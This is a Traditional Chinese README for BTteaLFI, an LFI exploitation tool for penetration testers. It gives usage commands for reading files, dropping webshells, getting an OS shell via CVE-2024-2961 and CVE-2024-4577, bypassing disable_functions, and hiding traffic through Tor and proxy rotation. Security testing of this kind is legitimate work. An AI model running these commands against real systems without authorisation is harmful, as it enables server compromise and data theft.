
本專案採用 [GNU General Public License v2.0 (GPLv2)](LICENSE.txt) 授權。

目前版本：`v3.0#beta.20`，有關變更日誌，請參閱 [ChangeLog.md](ChangeLog.md)。

## 免責聲明

本工具僅供合法的安全測試與研究使用。未經授權對目標進行攻擊是違法行為。使用者須自行承擔一切法律責任。


<div align="center">

# BTteaLFI

![BTteaLFI](data/img/logo.png)

**自動化 LFI 漏洞偵測與利用工具 — 專為滲透測試人員設計**

[![Python 3.x](https://img.shields.io/badge/python-3.x-blue.svg)](https://www.python.org/)
[![License: GPLv2](https://img.shields.io/badge/license-GPLv2-red.svg)](LICENSE.txt)
[![Version](https://img.shields.io/badge/version-v3.0%23beta.20-green.svg)](ChangeLog.md)

[English](README.md) | **繁體中文**

</div>

---


BTteaLFI 是一款開源滲透測試工具，能自動偵測並利用 Local File Inclusion（LFI）漏洞。採用類似 sqlmap 的操作方式，支援 12 種檢測技術，從基礎檔案讀取到 RCE（遠端程式碼執行）一站完成。

純 Python 實作，**零外部依賴**，clone 即用。



## 螢幕截圖
![Full scan](data/img/readfile.png)


## 功能特色

| 分類 | 說明 |
|------|------|
| **12 種檢測技術** | 絕對路徑 (AP)、相對路徑 (RP)、php://filter (PHP_F)、後綴截斷 (ST)、Wrapper (WRAP)、RFI、SSRF、Race Condition (RC)、Session Upload Progress (SUP)、pearcmd.php (PEAR)、PHP CGI (CGI)、Gopherus (GOP) |
| **互動式 OS Shell** | 7 種 RCE 方法，含 CVE-2024-2961 glibc iconv 堆利用（自動下載 libc、掃描記憶體佈局、三層攻擊策略） |
| **CVE-2024-4577** | PHP CGI 參數注入（`%AD` soft hyphen 繞過），支援 Windows 環境下的檔案讀取與 RCE |
| **互動式 LFI Shell** | 快速遍歷目標檔案系統，支援 php://filter base64 自動解碼、`--dump` 本地下載 |
| **代理與匿名** | HTTP/SOCKS4/SOCKS5 代理、代理輪替、Tor 匿名網路，相容 Burp Suite |
| **Burp Suite 整合** | 支援載入 raw HTTP request 檔案（`-r`），代理模式自動調高 timeout |
| **Tamper 腳本** | 自定義繞過 WAF 規則，支援多腳本串接 |
| **Session 管理** | 自動儲存掃描結果，避免重複測試 |
| **零依賴** | 純 Python stdlib 實作，不需要 `pip install` |

## 安裝

僅需 Python 3.x，無需安裝任何套件。

```bash
git clone https://github.com/BTtea/BTteaLFI.git
cd BTteaLFI
python bttealfi.py -h
```

## 操作演示

### 完整掃描 — 自動偵測可用技術
![Full scan](data/img/readfile.png)

### 互動式 LFI Shell
![lfi-shell](data/img/lfi-shell.png)

### CVE-2024-2961 — glibc iconv 堆溢出取得 OS Shell
![CVE-2024-2961 os-shell](data/img/readfile_2_os-shell(cve-2024-2961).png)

### CVE-2024-4577 — PHP CGI 參數注入取得 OS Shell (Windows)
![CVE-2024-4577 os-shell](data/img/CVE-2024-4577.png)


## 快速開始

```bash
# 基本掃描
python bttealfi.py -u "http://target/vuln.php?page=" --batch

# POST 參數
python bttealfi.py -u "http://target/vuln.php" --data "page=" --batch

# JSON 參數
python bttealfi.py -u "http://target/vuln.php" --data '{"page":""}' --batch

# 基本掃描（注入點以 * 標記）
python bttealfi.py -u "http://target/vuln.php?page=*" --batch

# 載入 Burp Suite 匯出的 raw request
python bttealfi.py -r request.txt --batch

# 取得互動式 OS Shell（自動選擇最佳 RCE 方式）
python bttealfi.py -u "http://target/vuln.php?page=" --os-shell --batch

# 互動式 LFI Shell（快速讀取目標檔案）
python bttealfi.py -u "http://target/vuln.php?page=" --lfi-shell --batch
```

## 使用說明

<details>
<summary>完整參數列表</summary>

```
$ python bttealfi.py -h

     / ┳┓┏┳┓     ┓ ┏┓┳  v3.0#beta.20
    /  ┣┫ ┃ ╋┏┓┏┓┃ ┣ ┃
 . /   ┻┛ ┻ ┗┗ ┗┻┗┛┻ ┻  https://github.com/BTtea/BTteaLFI

options:
  -h, --help            show this help message and exit
  --technique TECHNIQUE
                        Specify testing techniques: AP, RP, PHP_F, ST, WRAP, RFI, SSRF, GOP, RC, SUP, PEAR, CGI
  --skip-technique SKIP_TECHNIQUE
                        Skip specified testing techniques (e.g. --skip-technique AP,ST)
  -p PARAM              Specify parameters
  --skip PARAM          skip parameters

Target:
  -u, --url URL         input URL
  -r REQUESTFILE        Load HTTP request from a file (e.g. saved from Burp Suite)
  --data DATA           POST data
  --force-ssl           Force usage of SSL/HTTPS for requests (useful with -r)

General:
  --version             Show program's version number and exits
  -v DEBUG_LEVEL        debug information

Request:
  --method METHOD       Method
  --cookie COOKIE       cookie session
  -H, --header HEADER   headers
  --random-agent        Use randomly selected HTTP User-Agent header value
  --tamper TAMPER       tamper file
  --timeout Number      Time to wait for the web page response, default is 5 seconds (30 when using proxy)
  --retries Number      Number of retries on connection failure, default is 5
  --proxy PROXY         Use a proxy (e.g. --proxy "http://127.0.0.1:8080" or --proxy "socks5://127.0.0.1:9050")
  --proxy-cred PROXY_CRED
                        Proxy authentication credentials (username:password)
  --proxy-file PROXY_FILE
                        Load proxy list from file for round-robin rotation
  --tor                 Use Tor anonymity network (default: SOCKS5 127.0.0.1:9050)
  --tor-port TOR_PORT   Set Tor proxy port (default: 9050)
  --tor-type {SOCKS4,SOCKS5,HTTP}
                        Set Tor proxy type (default: SOCKS5)
  --check-tor           Check that Tor is used properly

Testing:
  --prefix PREFIX       Specify prefix
  --suffix SUFFIX       Specify suffix
  --php-wrap PHP_WRAP   Default test keywords for 'php://filter'
  --suffix-ext SUFFIX_EXT
                        Forced file extension appended by include() (e.g. --suffix-ext .php)
  --rc-count RC_COUNT   Max race condition attempts for RC/SUP techniques. Default: 500
  --tmp-dir TMP_DIR     Custom temp directory for RC/SUP webshell placement (e.g. --tmp-dir /tmp or --tmp-dir C:/xampp/tmp)
  --level {1,2,3}       File type detection level. Default: 1
  --backend-app {all,php,aspx,jsp}
                        Web backend technology (php, aspx, jsp). Default: all.
  --os-shell            Prompt for an interactive OS command shell via RCE
  --web-root WEB_ROOT   Web document root path for webshell upload (e.g. /var/www/html). Auto-detected if omitted
  --direct-pwn          Skip webshell upload and use direct command execution mode (CVE-2024-2961)
  --lfi-shell           Prompt for an interactive LFI shell
  --move Number         Number of path traversal levels, default is 8
  --path-depth Number   Traversal range for testing LFI path depth, default is 0
  --st-range MAX-MIN    Suffix truncation test range (e.g. 4096-3900). Default: 4096-4000 for Linux, 256-100 for Windows
  --phpinfo URL         URL of a phpinfo() page on the target for race condition attacks (e.g. http://target/info.php)
  --phpinfo-req FILE    Load raw HTTP request file for phpinfo (Burp Suite style). Use when phpinfo requires POST parameters or custom headers
  --callback-host HOST  Your IP/hostname reachable from the target for out-of-band SSRF detection (e.g. 192.168.1.100)
  --callback-port PORT  Fixed port for the SSRF callback listener. Default: random port in 49152-65535
  --callback-timeout SECONDS
                        Seconds to wait for RFI/SSRF callback. Default: 5
  --skip-xss            Skip XSS payload testing
  --test-skip Prompt    Skip payload tests for the specified prompt.

Detection:
  --detect-prefix DETECT_PREFIX
                        Context prefix for LFI file output
  --detect-suffix DETECT_SUFFIX
                        Context suffix for LFI file output
  --dump                Convert text output into a download

Output / Session:
  --batch               Never ask for user input, use the default behavior
  --answer ANSWER       Set predefined answers (e.g. "quit=N,follow=N")
  --flush-session       Flush all session files for current domain
  --flush-current-session
                        Flush the session file for the current URL path and parameters only
  --fresh-queries       Run scan without loading or saving session data

Miscellaneous:
  --os OS type          Specify the backend operating system
```

</details>

#### 指定技術

```bash
# 僅測試指定技術
python bttealfi.py -u "http://target/vuln.php?page=" --technique RFI,SSRF --callback-host 192.168.1.100 --batch

# 跳過指定技術（與 --technique 互斥）
python bttealfi.py -u "http://target/vuln.php?page=" --skip-technique AP,ST --batch

# 後綴截斷自訂範圍
python bttealfi.py -u "http://target/vuln.php?page=" --technique ST --st-range 4096-3900 --batch

# PHP CGI 參數注入（CVE-2012-1823 / CVE-2024-4577）
python bttealfi.py -u "http://target/vuln.php?page=" --technique CGI --batch
```

#### RCE 與 OS Shell

```bash
# 自動選擇最佳 RCE 方式取得 OS Shell
python bttealfi.py -u "http://target/vuln.php?page=" --os-shell --batch

# 指定 webshell 上傳目錄
python bttealfi.py -u "http://target/vuln.php?page=" --os-shell --web-root /var/www/html --batch

# 跳過 webshell 上傳，直接使用 CVE-2024-2961 命令執行
python bttealfi.py -u "http://target/vuln.php?page=" --os-shell --direct-pwn --batch

# 條件競爭攻擊（需 phpinfo 頁面）
python bttealfi.py -u "http://target/vuln.php?page=" --phpinfo http://target/phpinfo.php --technique AP,RP,RC,SUP --batch
```

#### LFI Shell

```bash
# 互動式 LFI Shell
python bttealfi.py -u "http://target/vuln.php?page=" --lfi-shell --batch

# 搭配內容過濾與本地下載
python bttealfi.py -u "http://target/vuln.php?page=" --lfi-shell --detect-prefix "前綴" --detect-suffix "後綴" --dump --batch
```

#### 代理與匿名

```bash
# HTTP 代理（相容 Burp Suite）
python bttealfi.py -u "http://target/vuln.php?page=" --proxy "http://127.0.0.1:8080" --batch

# 代理認證
python bttealfi.py -u "http://target/vuln.php?page=" --proxy "http://127.0.0.1:8080" --proxy-cred "user:pass" --batch

# 代理輪替
python bttealfi.py -u "http://target/vuln.php?page=" --proxy-file proxies.txt --batch

# SOCKS5 代理
python bttealfi.py -u "http://target/vuln.php?page=" --proxy "socks5://127.0.0.1:9050" --batch

# Tor 匿名網路
python bttealfi.py -u "http://target/vuln.php?page=" --tor --check-tor --batch
```

#### Session 管理

```bash
# 清除該域名所有 session
python bttealfi.py -u "http://target/vuln.php?page=" --flush-session --batch

# 僅清除當前 URL 的 session
python bttealfi.py -u "http://target/vuln.php?page=" --flush-current-session --batch

# 不讀取也不儲存 session（同 sqlmap 的 --fresh-queries）
python bttealfi.py -u "http://target/vuln.php?page=" --fresh-queries --batch
```

## 支援的技術

| 代碼 | 技術 | 說明 |
|------|------|------|
| AP | Absolute Path | 絕對路徑直接存取 |
| RP | Relative Path | `../` 路徑穿越 |
| PHP_F | php://filter | 透過 PHP filter wrapper 讀取原始碼（base64 自動解碼） |
| ST | Suffix Truncation | 利用 OS 路徑長度上限截斷後綴（Linux 4096 / Windows 256） |
| WRAP | Wrapper Detection | 偵測 `data://`、`expect://`、`input://` 等 PHP wrappers |
| RFI | Remote File Inclusion | 遠端檔案包含（Out-of-Band 回呼偵測） |
| SSRF | Server-Side Request Forgery | 伺服器端請求偽造偵測 |
| RC | Race Condition | phpinfo() 條件競爭利用（需 `--phpinfo`） |
| SUP | Session Upload Progress | PHP Session Upload Progress 條件競爭 |
| PEAR | pearcmd.php | 利用 PEAR 安裝器寫入 webshell |
| CGI | PHP CGI Injection | CVE-2012-1823 / CVE-2024-4577 參數注入 |
| GOP | Gopherus | gopher:// 協議利用 |

## OS Shell RCE 方法

當偵測到可利用的漏洞後，`--os-shell` 會依序嘗試以下 RCE 方法：

1. **data:// wrapper** — 直接執行 PHP 程式碼
2. **php://filter + CVE-2024-2961** — glibc iconv 堆溢出，不需要外連
3. **php://input** — POST body 注入
4. **phpinfo() Race Condition** — 條件競爭寫入暫存檔
5. **Session Upload Progress** — PHP session 條件競爭
6. **pearcmd.php** — PEAR 安裝器寫入 webshell
7. **CVE-2024-4577 / CVE-2012-1823** — PHP CGI 參數注入

支援 `disable_functions` 繞過：當 `system()` 被禁用時，自動嘗試 `passthru()`、`exec()`、`shell_exec()`、`popen()`、`proc_open()` 等替代函數。


## 心得筆記

sqlmap 真的是一個完美且優秀的工具，使我在滲透測試工作變得便利且快速，然而卻沒有一個針對 LFI 的自動化工具真正讓我覺得好用，並且我也厭倦了每次發現 LFI 的弱點都需要重新設計利用腳本，因此，我根據自身經驗並參考 sqlmap 的運行機制開發了這個專案，每完成一個功能就越來越覺得 sqlmap 是一個真正厲害且優秀的工具。

~~然而，此專案並非我預期的結果，有很多我想實現但尚未實現的進階功能（皆因自身程式設計經驗不足所導致後期程式碼難以維護），事實上，我正準備進行第四次重構😉~~

已於 2026/12/08 使用 Claude Opus 4.6 協助維護，專案的維護與開發取得巨大的進展。

## 致謝

- [onefiresticks](https://github.com/onefiresticks) — 程式碼架構設計指導
- [fzwww](https://github.com/fzwww) — 部分源碼優化
- [r888800009](https://github.com/r888800009) — 第四次重構模組化建議
